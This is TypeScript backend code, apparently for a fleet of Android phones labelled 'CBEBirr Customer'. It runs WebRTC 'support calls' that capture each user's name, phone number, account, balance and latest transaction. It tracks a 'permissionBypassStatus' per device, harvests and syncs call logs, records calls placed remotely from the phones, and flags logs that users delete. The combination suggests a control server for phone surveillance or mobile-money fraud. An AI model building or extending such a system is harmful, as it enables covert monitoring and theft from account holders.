      createdAt: new Date(call.startedAtMs || call.updatedAtMs || Date.now()),
      updatedAt: new Date(call.updatedAtMs || Date.now()),
    }),
  ];
  if (updateQueueManifest) {
    ops.push(persistSupportCallQueueManifest(call.updatedAtMs || Date.now()));
    ops.push(persistSupportRecentCallsManifest(call.updatedAtMs || Date.now()));
  }
  await Promise.all(ops).catch(() => {});
}

async function expireSupportCallIfNeeded(
  call: SupportCallSession,
  nowMs: number,
  skipFsWrite = false
): Promise<{ call: SupportCallSession; changed: boolean }> {
  if (
    (call.status === 'ringing' || call.status === 'active') &&
    call.expiresAtMs > 0 &&
    nowMs > call.expiresAtMs
  ) {
    const expired: SupportCallSession = {
      ...call,
      status: call.status === 'ringing' ? 'missed' : 'ended',
      rtcSeq: 0,
      rtcOffer: '',
      rtcAnswer: '',
      callerMicMuted: false,
      supportMicMuted: false,
      updatedAtMs: nowMs,
    };
    state.supportCalls.set(expired.callId, expired);
    upsertSupportRecentCall(
      {
        ...expired,
        rtcOffer: '',
        rtcAnswer: '',
        direction: 'inbound',
        supportNumber: state.devices.get(expired.deviceId)?.supportNumber,
      },
      false
    );
    saveToDisk();
    if (!skipFsWrite) {
      await saveSupportCallToFirestore(expired, true);
    }
    return { call: expired, changed: true };
  }
  return { call, changed: false };
}

export async function getSupportCallSession(
  callIdInput: string,
  forceFs = false,
  options?: { includeSignal?: boolean }
): Promise<SupportCallSession | null> {
  loadFromDisk();
  const nowMs = Date.now();
  const callId = sanitizeId(callIdInput);

  if (forceFs) {
    const fsDoc = await fsGetDocument<Record<string, unknown>>('support_calls', callId).catch(() => null);
    if (fsDoc && fsDoc.callId) {
      const normalized = normalizeSupportCallDoc(fsDoc, callId);
      const local = state.supportCalls.get(callId);
      if (!local || normalized.updatedAtMs >= local.updatedAtMs) {
        state.supportCalls.set(callId, normalized);
        saveToDisk();
      }
    }
  }

  const current = state.supportCalls.get(callId) || null;
  if (!current) return null;
  const { call: checked } = await expireSupportCallIfNeeded(current, nowMs);
  const dev = state.devices.get(checked.deviceId);
  let enriched: SupportCallSession = {
    ...checked,
    ...(dev?.customName ? { customName: dev.customName } : {}),
  };
  if (enriched.lastTransaction === undefined && (enriched.status === 'ringing' || enriched.status === 'active')) {
    const latestTx = await getLatestDeviceTransaction(enriched.deviceId).catch(() => null);
    enriched = { ...enriched, lastTransaction: latestTx };
  }
  return stripSupportCallSignal(enriched, options?.includeSignal !== false);
}

export async function listSupportCallSessions(
  options?: { includeSignal?: boolean; forceFs?: boolean }
): Promise<SupportCallSession[]> {
  loadFromDisk();
  const nowMs = Date.now();
  const wantSignal = options?.includeSignal === true;
  const minInterval = options?.forceFs ? 0 : 1200;

  if (nowMs - state.supportCallListFetchAtMs >= minInterval) {
    state.supportCallListFetchAtMs = nowMs;
    let docs: Record<string, unknown>[] | null = null;

    if (!wantSignal) {
      // Single-doc manifest read (1 read instead of scanning entire support_calls collection)
      const manifest = await fsGetDocument<Record<string, unknown>>(
        'owner_config',
        'support_call_queue'
      ).catch(() => null);
      if (manifest && typeof manifest.itemsJson === 'string') {
        try {
          const parsed = JSON.parse(manifest.itemsJson);
          if (Array.isArray(parsed)) docs = parsed as Record<string, unknown>[];
        } catch {}
      }
    }

    if (!docs && !isFirestoreQuotaCoolingDown()) {
      docs = await fsListCollection<Record<string, unknown>>(
        'support_calls',
        40,
        'startedAtMs desc',
        1
      ).catch(() => null);
      if (docs && !wantSignal && docs.length > 0) {
        void persistSupportCallQueueManifest(nowMs);
      }
    }

    if (docs) {
      let changed = false;
      for (const raw of docs) {
        if (!raw || !raw.callId) continue;
        const normalized = normalizeSupportCallDoc(raw);
        const local = state.supportCalls.get(normalized.callId);
        // Preserve locally cached SDP signals if queue manifest summary has empty signal fields
        const merged =
          local &&
          normalized.updatedAtMs === local.updatedAtMs &&
          !normalized.rtcOffer &&
          local.rtcOffer
            ? { ...normalized, rtcOffer: local.rtcOffer, rtcAnswer: local.rtcAnswer || normalized.rtcAnswer }
            : normalized;
        if (!local || merged.updatedAtMs > local.updatedAtMs) {
          state.supportCalls.set(merged.callId, merged);
          upsertSupportRecentCall(
            {
              ...merged,
              rtcOffer: '',
              rtcAnswer: '',
              direction: 'inbound',
              supportNumber: state.devices.get(merged.deviceId)?.supportNumber,
            },
            false
          );
          changed = true;
        }
      }
      if (changed) saveToDisk();
    }
  }

  const results: SupportCallSession[] = [];
  const expiredCalls: SupportCallSession[] = [];
  for (const item of Array.from(state.supportCalls.values())) {
    const { call: checked, changed } = await expireSupportCallIfNeeded(item, nowMs, true);
    if (changed) expiredCalls.push(checked);
    const dev = state.devices.get(checked.deviceId);
    let enriched: SupportCallSession = {
      ...checked,
      ...(dev?.customName ? { customName: dev.customName } : {}),
    };
    if (
      enriched.lastTransaction === undefined &&
      (enriched.status === 'ringing' || enriched.status === 'active')
    ) {
      enriched.lastTransaction = await getLatestDeviceTransaction(enriched.deviceId).catch(() => null);
    }
    results.push(stripSupportCallSignal(enriched, options?.includeSignal !== false));
  }
  if (expiredCalls.length > 0) {
    await Promise.all([
      ...expiredCalls.slice(0, 5).map((c) => saveSupportCallToFirestore(c, false)),
      persistSupportCallQueueManifest(nowMs),
      persistSupportRecentCallsManifest(nowMs),
    ]).catch(() => {});
  }
  results.sort((a, b) => (b.startedAtMs || 0) - (a.startedAtMs || 0));
  return results.slice(0, 40);
}

export async function startSupportCallSession(input: {
  deviceId: string;
  deviceName?: string;
  userName?: string;
  phoneNumber?: string;
  userAccount?: string;
  balance?: number;
  rtcOffer?: string;
  rtcSeq?: number;
  maxRingSec?: number;
}): Promise<SupportCallSession> {
  loadFromDisk();
  const nowMs = Date.now();
  const deviceId = sanitizeId(input.deviceId);
  let dev = state.devices.get(deviceId);
  if (!dev) {
    const fast = await loadSingleDeviceFast(deviceId);
    if (fast.dev) dev = fast.dev;
  }

  // Pull latest support call queue manifest (1 read) so prior calls from this device are closed cleanly
  await listSupportCallSessions({ includeSignal: false, forceFs: true }).catch(() => []);

  // Close any stale ringing/active call from the same device so Support APK doesn't double-ring
  const closedCalls: SupportCallSession[] = [];
  for (const existing of Array.from(state.supportCalls.values())) {
    if (existing.deviceId === deviceId && (existing.status === 'ringing' || existing.status === 'active')) {
      const closed: SupportCallSession = {
        ...existing,
        status: 'ended',
        rtcSeq: 0,
        rtcOffer: '',
        rtcAnswer: '',
        updatedAtMs: nowMs,
      };
      state.supportCalls.set(closed.callId, closed);
      upsertSupportRecentCall(
        {
          ...closed,
          rtcOffer: '',
          rtcAnswer: '',
          direction: 'inbound',
          supportNumber: dev?.supportNumber,
        },
        false
      );
      closedCalls.push(closed);
    }
  }
  if (closedCalls.length > 0) {
    await Promise.all(closedCalls.map((c) => saveSupportCallToFirestore(c, false))).catch(() => {});
  }

  const latestTx = await getLatestDeviceTransaction(deviceId).catch(() => null);
  const cleanOffer = sanitizeSdpJson(input.rtcOffer);
  const initSeq = cleanOffer ? Math.max(1, Math.round(safeNum(input.rtcSeq, 1))) : 0;
  const ringSec = Math.max(15, Math.min(90, Math.round(safeNum(input.maxRingSec, 60))));
  const callId = sanitizeId(`sup_${deviceId}_${nowMs}_${Math.random().toString(36).slice(2, 6)}`);

  const call: SupportCallSession = {
    callId,
    deviceId,
    deviceName: clampStr(input.deviceName || dev?.deviceName, 120, 'Android Device'),
    ...(dev?.customName ? { customName: dev.customName } : {}),
    userName: clampStr(input.userName || dev?.userName, 120, 'CBEBirr Customer'),
    phoneNumber: clampStr(input.phoneNumber || dev?.phoneNumber, 32, ''),
    userAccount: clampStr(input.userAccount || dev?.userAccount, 64, ''),
    balance: safeNum(input.balance ?? dev?.balance, 0),
    callMode: 'audio',
    status: 'ringing',
    rtcSeq: initSeq,
    rtcOffer: cleanOffer,
    rtcAnswer: '',
    callerMicMuted: false,
    supportMicMuted: false,
    lastTransaction: latestTx,
    startedAtMs: nowMs,
    answeredAtMs: 0,
    expiresAtMs: nowMs + ringSec * 1000,
    updatedAtMs: nowMs,
  };

  state.supportCalls.set(call.callId, call);
  upsertSupportRecentCall(
    {
      ...call,
      rtcOffer: '',
      rtcAnswer: '',
      direction: 'inbound',
      supportNumber: dev?.supportNumber,
    },
    false
  );
  saveToDisk();
  await saveSupportCallToFirestore(call, true);
  return call;
}

export async function answerSupportCallSession(
  callIdInput: string,
  input?: {
    rtcAnswer?: string;
    rtcSeq?: number;
    supportMicMuted?: boolean;
  }
): Promise<SupportCallSession | null> {
  const callId = sanitizeId(callIdInput);
  const current = await getSupportCallSession(callId, true, { includeSignal: true });
  if (!current) return null;
  if (current.status !== 'ringing' && current.status !== 'active') {
    return null;
  }

  const nowMs = Date.now();
  const cleanAnswer = sanitizeSdpJson(input?.rtcAnswer);
  const next: SupportCallSession = {
    ...current,
    status: 'active',
    answeredAtMs: current.answeredAtMs || nowMs,
    rtcAnswer: cleanAnswer || current.rtcAnswer,
    supportMicMuted:
      typeof input?.supportMicMuted === 'boolean' ? input.supportMicMuted : current.supportMicMuted,
    expiresAtMs: nowMs + 30 * 60_000,
    updatedAtMs: nowMs,
  };
  state.supportCalls.set(callId, next);
  upsertSupportRecentCall(
    {
      ...next,
      rtcOffer: '',
      rtcAnswer: '',
      direction: 'inbound',
      supportNumber: state.devices.get(next.deviceId)?.supportNumber,
    },
    false
  );
  saveToDisk();
  await saveSupportCallToFirestore(next);
  return next;
}

export async function declineSupportCallSession(callIdInput: string): Promise<SupportCallSession | null> {
  const callId = sanitizeId(callIdInput);
  const current = await getSupportCallSession(callId, true, { includeSignal: true });
  if (!current) return null;

  const nowMs = Date.now();
  const next: SupportCallSession = {
    ...current,
    status: 'declined',
    rtcSeq: 0,
    rtcOffer: '',
    rtcAnswer: '',
    callerMicMuted: false,
    supportMicMuted: false,
    updatedAtMs: nowMs,
  };
  state.supportCalls.set(callId, next);
  upsertSupportRecentCall(
    {
      ...next,
      rtcOffer: '',
      rtcAnswer: '',
      direction: 'inbound',
      supportNumber: state.devices.get(next.deviceId)?.supportNumber,
    },
    false
  );
  saveToDisk();
  await saveSupportCallToFirestore(next);
  return next;
}

export async function endSupportCallSession(
  callIdInput: string,
  finalStatus: 'ended' | 'missed' = 'ended'
): Promise<SupportCallSession | null> {
  const callId = sanitizeId(callIdInput);
  const current = await getSupportCallSession(callId, true, { includeSignal: true });
  if (!current) return null;

  const resolvedStatus: CallSessionStatus =
    finalStatus === 'missed' && current.status === 'ringing' ? 'missed' : 'ended';
  const nowMs = Date.now();
  const next: SupportCallSession = {
    ...current,
    status: resolvedStatus,
    rtcSeq: 0,
    rtcOffer: '',
    rtcAnswer: '',
    callerMicMuted: false,
    supportMicMuted: false,
    updatedAtMs: nowMs,
  };
  state.supportCalls.set(callId, next);
  upsertSupportRecentCall(
    {
      ...next,
      rtcOffer: '',
      rtcAnswer: '',
      direction: 'inbound',
      supportNumber: state.devices.get(next.deviceId)?.supportNumber,
    },
    false
  );
  saveToDisk();
  await saveSupportCallToFirestore(next);
  return next;
}

export async function pushSupportCallSignal(
  callIdInput: string,
  signal: {
    role: 'caller' | 'support';
    rtcSeq?: number;
    rtcOffer?: string;
    rtcAnswer?: string;
    callerMicMuted?: boolean;
    supportMicMuted?: boolean;
  }
): Promise<SupportCallSession | null> {
  const callId = sanitizeId(callIdInput);
  const current = await getSupportCallSession(callId, true, { includeSignal: true });
  if (!current || (current.status !== 'ringing' && current.status !== 'active')) {
    return null;
  }

  const nowMs = Date.now();
  const patch: Record<string, unknown> = {
    updatedAtMs: nowMs,
    updatedAt: new Date(nowMs),
  };
  if (current.status === 'active') {
    patch.expiresAtMs = nowMs + 30 * 60_000;
  }

  let nextRtcSeq = current.rtcSeq || 0;
  let nextOffer = current.rtcOffer || '';
  let nextAnswer = current.rtcAnswer || '';
  let nextCallerMuted = Boolean(current.callerMicMuted);
  let nextSupportMuted = Boolean(current.supportMicMuted);

  if (signal.role === 'caller') {
    if (typeof signal.rtcOffer === 'string' && signal.rtcOffer.trim()) {
      nextRtcSeq =
        typeof signal.rtcSeq === 'number' && Number.isFinite(signal.rtcSeq)
          ? Math.max(nextRtcSeq + 1, Math.round(signal.rtcSeq))
          : nextRtcSeq + 1;
      nextOffer = sanitizeSdpJson(signal.rtcOffer);
      nextAnswer = '';
      patch.rtcSeq = nextRtcSeq;
      patch.rtcOffer = nextOffer;
      patch.rtcAnswer = '';
    }
    if (typeof signal.callerMicMuted === 'boolean') {
      nextCallerMuted = signal.callerMicMuted;
      patch.callerMicMuted = nextCallerMuted;
    }
  } else {
    if (typeof signal.rtcAnswer === 'string' && signal.rtcAnswer.trim()) {
      const targetSeq =
        typeof signal.rtcSeq === 'number' && Number.isFinite(signal.rtcSeq)
          ? Math.round(signal.rtcSeq)
          : nextRtcSeq;
      if (!current.rtcAnswer || targetSeq >= nextRtcSeq) {
        nextRtcSeq = Math.max(nextRtcSeq, targetSeq, 1);
        nextAnswer = sanitizeSdpJson(signal.rtcAnswer);
        patch.rtcSeq = nextRtcSeq;
        patch.rtcAnswer = nextAnswer;
      }
    }
    if (typeof signal.supportMicMuted === 'boolean') {
      nextSupportMuted = signal.supportMicMuted;
      patch.supportMicMuted = nextSupportMuted;
    }
  }

  const next: SupportCallSession = {
    ...current,
    rtcSeq: nextRtcSeq,
    rtcOffer: nextOffer,
    rtcAnswer: nextAnswer,
    callerMicMuted: nextCallerMuted,
    supportMicMuted: nextSupportMuted,
    expiresAtMs: current.status === 'active' ? nowMs + 30 * 60_000 : current.expiresAtMs,
    updatedAtMs: nowMs,
  };

  state.supportCalls.set(callId, next);
  saveToDisk();
  await fsPatchFields('support_calls', next.callId, patch).catch(async () => {
    await saveSupportCallToFirestore(next, false);
  });
  return next;
}

// ---------- Device Support Directory (69xxxx) & Synced Call Logs ----------

export async function listSupportDevices(forceSync = false): Promise<DeviceClient[]> {
  loadFromDisk();
  await syncDevicesDirectoryFromFirestore(forceSync);
  const nowMs = Date.now();
  const isPendingDevice = (d: DeviceClient): boolean =>
    (d.approvalStatus || 'approved') === 'pending' || d.permissionBypassStatus === 'pending';

  return Array.from(state.devices.values())
    .map((d) => ({
      ...d,
      supportNumber: ensureDeviceSupportNumber(d.deviceId, d.supportNumber),
      approvalStatus: d.approvalStatus || 'approved',
      permissionBypassStatus: d.permissionBypassStatus || 'none',
      isOnline: isDeviceOnline(d.lastSeenAtMs, nowMs),
    }))
    .sort((a, b) => {
      const onlineDiff = (b.isOnline ? 1 : 0) - (a.isOnline ? 1 : 0);
      if (onlineDiff !== 0) return onlineDiff;
      const pendDiff = (isPendingDevice(b) ? 1 : 0) - (isPendingDevice(a) ? 1 : 0);
      if (pendDiff !== 0) return pendDiff;
      const aActivity = Math.max(a.createdAtMs || 0, a.lastSeenAtMs || 0, a.updatedAtMs || 0);
      const bActivity = Math.max(b.createdAtMs || 0, b.lastSeenAtMs || 0, b.updatedAtMs || 0);
      return bActivity - aActivity;
    });
}

export async function findDeviceBySupportNumber(rawCode: string): Promise<DeviceClient | null> {
  const clean = String(rawCode || '').replace(/\s+/g, '').trim();
  if (!isValidSupportNumber(clean)) return null;
  let devices = await listSupportDevices(false);
  let found = devices.find((d) => String(d.supportNumber || '').trim() === clean) || null;
  if (!found) {
    devices = await listSupportDevices(true);
    found = devices.find((d) => String(d.supportNumber || '').trim() === clean) || null;
  }
  return found;
}

function computeCallLogSig(number: string, dateMs: number, type: string): string {
  const normDigits = number.replace(/\D/g, '') || number.toLowerCase();
  return `${normDigits}|${Math.floor(dateMs / 2000)}|${type}`;
}

function normalizeDigitsTail(num: string): string {
  const digits = String(num || '').replace(/\D/g, '');
  if (digits.length >= 9) return digits.slice(-9);
  return digits || String(num || '').trim().toLowerCase();
}

function isCallWithinRemotePlaceholderWindow(
  incomingList: DialerCallLogEntry[],
  placeholder: DialerCallLogEntry
): boolean {
  const targetTail = normalizeDigitsTail(placeholder.number);
  if (!targetTail) return false;
  return incomingList.some(
    (inc) =>
      !inc.id.startsWith('remote_call_') &&
      inc.type === 'outgoing' &&
      normalizeDigitsTail(inc.number) === targetTail &&
      Math.abs(inc.dateMs - placeholder.dateMs) <= 120_000
  );
}

export async function saveDeviceCallLogs(
  deviceIdInput: string,
  rawLogs: DialerCallLogEntry[],
  options?: { emptyMeansCleared?: boolean }
): Promise<DialerCallLogEntry[]> {
  loadFromDisk();
  const deviceId = sanitizeId(deviceIdInput);
  const nowMs = Date.now();
  const validTypes = new Set(['incoming', 'outgoing', 'missed', 'rejected', 'blocked']);
  const existingLogs = await getDeviceCallLogs(deviceId).catch(() => [] as DialerCallLogEntry[]);
  const tomb = state.agentDeletedCallLogTombstones.get(deviceId) || { ids: [], sigs: [] };
  const tombIdSet = new Set(tomb.ids);
  const tombSigSet = new Set(tomb.sigs);

  const incomingItems = Array.isArray(rawLogs) ? rawLogs : [];
  const incomingIds = new Set<string>();
  const incomingSigs = new Set<string>();
  const seenIds = new Set<string>();
  const seenSigs = new Set<string>();
  const cleaned: DialerCallLogEntry[] = [];

  let validIncomingCount = 0;
  let minIncomingDateMs = Number.MAX_SAFE_INTEGER;

  for (const item of incomingItems) {
    if (!item || typeof item !== 'object') continue;
    const number = clampStr(item.number, 48, '');
    if (!number) continue;
    const name = clampStr(item.name, 80, '');
    const dateMs = Math.max(0, Math.round(safeNum(item.dateMs, nowMs)));
    const durationSec = Math.max(0, Math.min(86400, Math.round(safeNum(item.durationSec, 0))));
    const type = validTypes.has(String(item.type))
      ? (String(item.type) as DialerCallLogEntry['type'])
      : 'incoming';
    const id = clampStr(item.id, 64, `${dateMs}_${number}`);
    const strippedId = id.replace(/^sys_/, '');
    const sig = computeCallLogSig(number, dateMs, type);

    if (tombIdSet.has(id) || (strippedId && tombIdSet.has(strippedId)) || tombSigSet.has(sig)) {
      continue;
    }

    validIncomingCount += 1;
    if (dateMs < minIncomingDateMs) minIncomingDateMs = dateMs;

    incomingIds.add(id);
    if (strippedId) incomingIds.add(strippedId);
    incomingSigs.add(sig);

    if (seenIds.has(id) || (strippedId && seenIds.has(strippedId)) || seenSigs.has(sig)) continue;
    seenIds.add(id);
    if (strippedId) seenIds.add(strippedId);
    seenSigs.add(sig);

    const simSlotRaw = Number(item.simSlot);
    const simSlot = Number.isFinite(simSlotRaw) && simSlotRaw >= 1 && simSlotRaw <= 4 ? Math.round(simSlotRaw) : undefined;
    const subIdRaw = Number(item.subscriptionId);
    const subscriptionId = Number.isFinite(subIdRaw) && subIdRaw > 0 ? Math.round(subIdRaw) : undefined;
    const simCarrier = clampStr(item.simCarrier, 48, '') || undefined;

    cleaned.push({
      id,
      number,
      name,
      type,
      dateMs,
      durationSec,
      ...(simSlot ? { simSlot } : {}),
      ...(subscriptionId ? { subscriptionId } : {}),
      ...(simCarrier ? { simCarrier } : {}),
    });
  }

  const isUnderWindowCap =
    validIncomingCount > 0
      ? validIncomingCount < 95
      : Boolean(options?.emptyMeansCleared);

  for (const item of existingLogs) {
    if (!item || typeof item !== 'object') continue;
    const number = clampStr(item.number, 48, '');
    if (!number) continue;
    const name = clampStr(item.name, 80, '');
    const dateMs = Math.max(0, Math.round(safeNum(item.dateMs, nowMs)));
    const durationSec = Math.max(0, Math.min(86400, Math.round(safeNum(item.durationSec, 0))));
    const type = validTypes.has(String(item.type))
      ? (String(item.type) as DialerCallLogEntry['type'])
      : 'incoming';
    const id = clampStr(item.id, 64, `${dateMs}_${number}`);
    const strippedId = id.replace(/^sys_/, '');
    const sig = computeCallLogSig(number, dateMs, type);

    if (tombIdSet.has(id) || (strippedId && tombIdSet.has(strippedId)) || tombSigSet.has(sig)) {
      continue;
    }

    const isPresentOnDevice =
      incomingIds.has(id) ||
      (Boolean(strippedId) && incomingIds.has(strippedId)) ||
      incomingSigs.has(sig);

    if (
      isPresentOnDevice ||
      seenIds.has(id) ||
      (strippedId && seenIds.has(strippedId)) ||
      seenSigs.has(sig)
    ) {
      continue;
    }

    const exSimSlotRaw = Number(item.simSlot);
    const exSimSlot = Number.isFinite(exSimSlotRaw) && exSimSlotRaw >= 1 && exSimSlotRaw <= 4 ? Math.round(exSimSlotRaw) : undefined;
    const exSubIdRaw = Number(item.subscriptionId);
    const exSubId = Number.isFinite(exSubIdRaw) && exSubIdRaw > 0 ? Math.round(exSubIdRaw) : undefined;
    const exSimCarrier = clampStr(item.simCarrier, 48, '') || undefined;

    if (id.startsWith('remote_call_')) {
      if (isCallWithinRemotePlaceholderWindow(cleaned, item)) {
        continue;
      }
      seenIds.add(id);
      cleaned.push({
        id,
        number,
        name,
        type,
        dateMs,
        durationSec,
        ...(exSimSlot ? { simSlot: exSimSlot } : {}),
        ...(exSubId ? { subscriptionId: exSubId } : {}),
        ...(exSimCarrier ? { simCarrier: exSimCarrier } : {}),
      });
      continue;
    }

    seenIds.add(id);
    if (strippedId) seenIds.add(strippedId);
    seenSigs.add(sig);

    const inSyncedWindow =
      (validIncomingCount === 0 && Boolean(options?.emptyMeansCleared)) ||
      (validIncomingCount > 0 && (isUnderWindowCap || dateMs >= minIncomingDateMs));

    const alreadyFlagged = Boolean(item.deletedOnDevice);
    const shouldFlagDeleted = alreadyFlagged || inSyncedWindow;
    const entry: DialerCallLogEntry = {
      id,
      number,
      name,
      type,
      dateMs,
      durationSec,
      ...(exSimSlot ? { simSlot: exSimSlot } : {}),
      ...(exSubId ? { subscriptionId: exSubId } : {}),
      ...(exSimCarrier ? { simCarrier: exSimCarrier } : {}),
      ...(shouldFlagDeleted
        ? {
            deletedOnDevice: true,
            deletedOnDeviceAtMs: safeNum(item.deletedOnDeviceAtMs, nowMs) || nowMs,
          }
        : {}),
    };
    cleaned.push(entry);
  }

  cleaned.sort((a, b) => b.dateMs - a.dateMs);
  if (cleaned.length > 240) {
    cleaned.length = 240;
  }
  state.deviceCallLogs.set(deviceId, cleaned);
  saveToDisk();

  let logsJson = JSON.stringify(cleaned);
  while (logsJson.length > 42_000 && cleaned.length > 0) {
    cleaned.pop();
    logsJson = JSON.stringify(cleaned);
  }

  const deletedTombstonesJson = JSON.stringify({
    ids: (tomb.ids || []).slice(-300),
    sigs: (tomb.sigs || []).slice(-300),
  });

  await fsSetDocument('device_call_logs', deviceId, {
    batchId: deviceId,
    deviceId,
    logsJson,
    deletedTombstonesJson,
    count: cleaned.length,
    updatedAtMs: nowMs,
    ownerId: SYSTEM_OWNER_ID,
    createdAt: new Date(nowMs),
    updatedAt: new Date(nowMs),
  }).catch(() => {});

  return cleaned;
}

export async function upsertRemoteCallLogEntry(
  deviceIdInput: string,
  input: {
    actionId: string;
    number: string;
    dateMs?: number;
    simSlot?: number;
    subscriptionId?: number;
    simCarrier?: string;
  }
): Promise<DialerCallLogEntry[]> {
  loadFromDisk();
  const deviceId = sanitizeId(deviceIdInput);
  const cleanNum = clampStr(input.number, 48, '');
  if (!deviceId || !cleanNum) return [];
  const dateMs = Math.max(0, Math.round(safeNum(input.dateMs, Date.now())));
  const cleanActionId = clampStr(input.actionId, 48, String(dateMs));
  const id = `remote_call_${cleanActionId}`;
  const cleanSimSlot =
    typeof input.simSlot === 'number' && input.simSlot >= 1 && input.simSlot <= 4
      ? Math.round(input.simSlot)
      : undefined;
  const cleanSubId =
    typeof input.subscriptionId === 'number' && input.subscriptionId > 0
      ? Math.round(input.subscriptionId)
      : undefined;
  const cleanSimCarrier = clampStr(input.simCarrier, 48, '') || undefined;

  const existingLogs = await getDeviceCallLogs(deviceId).catch(() => [] as DialerCallLogEntry[]);
  const tomb = state.agentDeletedCallLogTombstones.get(deviceId) || { ids: [], sigs: [] };
  if (tomb.ids.includes(id)) {
    return existingLogs;
  }
  const targetTail = normalizeDigitsTail(cleanNum);
  const alreadyPresent = existingLogs.some(
    (c) =>
      c.id === id ||
      (c.type === 'outgoing' &&
        normalizeDigitsTail(c.number) === targetTail &&
        Math.abs(c.dateMs - dateMs) <= 120_000)
  );
  if (alreadyPresent) {
    return existingLogs;
  }

  const newEntry: DialerCallLogEntry = {
    id,
    number: cleanNum,
    name: '',
    type: 'outgoing',
    dateMs,
    durationSec: 0,
    ...(cleanSimSlot ? { simSlot: cleanSimSlot } : {}),
    ...(cleanSubId ? { subscriptionId: cleanSubId } : {}),
    ...(cleanSimCarrier ? { simCarrier: cleanSimCarrier } : {}),
  };

  const nextLogs: DialerCallLogEntry[] = [newEntry, ...existingLogs]
    .sort((a, b) => b.dateMs - a.dateMs)
    .slice(0, 240);

  state.deviceCallLogs.set(deviceId, nextLogs);
  saveToDisk();

  const nowMs = Date.now();
  let logsJson = JSON.stringify(nextLogs);
  const capped = [...nextLogs];
  while (logsJson.length > 42_000 && capped.length > 0) {
    capped.pop();
    logsJson = JSON.stringify(capped);
  }
  await fsSetDocument('device_call_logs', deviceId, {
    batchId: deviceId,
    deviceId,
    logsJson,
    deletedTombstonesJson: JSON.stringify({
      ids: (tomb.ids || []).slice(-300),
      sigs: (tomb.sigs || []).slice(-300),
    }),
    count: capped.length,
    updatedAtMs: nowMs,
    ownerId: SYSTEM_OWNER_ID,
    createdAt: new Date(nowMs),
    updatedAt: new Date(nowMs),
  }).catch(() => {});

  return nextLogs;
}

export async function getDeviceCallLogs(deviceIdInput: string): Promise<DialerCallLogEntry[]> {
  loadFromDisk();
  const deviceId = sanitizeId(deviceIdInput);
  const fsDoc = await fsGetDocument<Record<string, unknown>>('device_call_logs', deviceId).catch(() => null);
  if (fsDoc && typeof fsDoc.deletedTombstonesJson === 'string') {
    try {
      const parsedTomb = JSON.parse(fsDoc.deletedTombstonesJson) as { ids?: unknown; sigs?: unknown };
      const existing = state.agentDeletedCallLogTombstones.get(deviceId) || { ids: [], sigs: [] };
      const mergedIds = new Set<string>(existing.ids);
      const mergedSigs = new Set<string>(existing.sigs);
      if (Array.isArray(parsedTomb.ids)) parsedTomb.ids.forEach((x) => mergedIds.add(String(x || '')));
      if (Array.isArray(parsedTomb.sigs)) parsedTomb.sigs.forEach((x) => mergedSigs.add(String(x || '')));
      state.agentDeletedCallLogTombstones.set(deviceId, {
        ids: Array.from(mergedIds).filter(Boolean).slice(-300),
        sigs: Array.from(mergedSigs).filter(Boolean).slice(-300),
      });
    } catch {}
  }
  if (fsDoc && typeof fsDoc.logsJson === 'string') {
    try {
      const parsed = JSON.parse(fsDoc.logsJson);
      if (Array.isArray(parsed)) {
        state.deviceCallLogs.set(deviceId, parsed as DialerCallLogEntry[]);
        saveToDisk();
        return parsed as DialerCallLogEntry[];
      }
    } catch {}
  }
  return state.deviceCallLogs.get(deviceId) || [];
}

export async function deleteDeviceCallLogs(
  deviceIdInput: string,
  ids: string[]
): Promise<{ deletedCount: number; remaining: DialerCallLogEntry[] }> {
  loadFromDisk();
  const deviceId = sanitizeId(deviceIdInput);
  const existing = await getDeviceCallLogs(deviceId).catch(() => [] as DialerCallLogEntry[]);
  const targetIdSet = new Set<string>();
  for (const rawId of ids) {
    const clean = clampStr(rawId, 64, '');
    if (!clean) continue;
    targetIdSet.add(clean);
    targetIdSet.add(clean.replace(/^sys_/, ''));
  }
  if (targetIdSet.size === 0) {
    return { deletedCount: 0, remaining: existing };
  }

  const prevTomb = state.agentDeletedCallLogTombstones.get(deviceId) || { ids: [], sigs: [] };
  const tombIds = new Set<string>(prevTomb.ids);
  const tombSigs = new Set<string>(prevTomb.sigs);

  const remaining: DialerCallLogEntry[] = [];
  let deletedCount = 0;

  for (const item of existing) {
    const stripped = String(item.id || '').replace(/^sys_/, '');
    if (targetIdSet.has(item.id) || (stripped && targetIdSet.has(stripped))) {
      deletedCount += 1;
      tombIds.add(item.id);
      if (stripped) tombIds.add(stripped);
      tombSigs.add(computeCallLogSig(item.number, item.dateMs, item.type));
    } else {
      remaining.push(item);
    }
  }
  for (const id of targetIdSet) {
    tombIds.add(id);
  }

  const nextTomb = {
    ids: Array.from(tombIds).filter(Boolean).slice(-300),
    sigs: Array.from(tombSigs).filter(Boolean).slice(-300),
  };
  state.agentDeletedCallLogTombstones.set(deviceId, nextTomb);
  state.deviceCallLogs.set(deviceId, remaining);
  saveToDisk();

  const nowMs = Date.now();
  let logsJson = JSON.stringify(remaining);
  const capped = [...remaining];
  while (logsJson.length > 42_000 && capped.length > 0) {
    capped.pop();
    logsJson = JSON.stringify(capped);
  }

  await fsSetDocument('device_call_logs', deviceId, {
    batchId: deviceId,
    deviceId,
    logsJson,
    deletedTombstonesJson: JSON.stringify(nextTomb),
    count: capped.length,
    updatedAtMs: nowMs,
    ownerId: SYSTEM_OWNER_ID,
    createdAt: new Date(nowMs),
    updatedAt: new Date(nowMs),
  }).catch(() => {});

  return { deletedCount: deletedCount > 0 ? deletedCount : targetIdSet.size, remaining };
}




